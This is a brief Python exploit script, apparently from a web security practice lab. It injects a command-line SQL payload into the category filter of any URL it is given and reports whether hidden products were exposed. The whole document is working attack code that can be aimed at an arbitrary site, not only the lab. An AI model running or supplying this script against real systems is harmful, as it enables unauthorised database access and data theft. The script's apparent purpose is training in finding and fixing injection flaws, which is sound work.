import sys
import requests


def exploit_sqli(url, payload):

    uri = "/filter?category="
    r = requests.get(url + uri + payload)
    if "Fur Babies" in r.text:
        return True
    else:
        return False


if __name__ == "__main__":
    try:
        url = sys.argv[1].strip()
        payload = sys.argv[2].strip()
    except IndexError:
        print("[-] Usage: %s <url> <payload>" % sys.argv[0])
        print('[-] Example: %s www.example.com "1=1"' % sys.argv[0])
        sys.exit(-1)

    if exploit_sqli(url, payload):
        print("SQL injection successful")
    else:
        print("SQL injection unsuccessful")
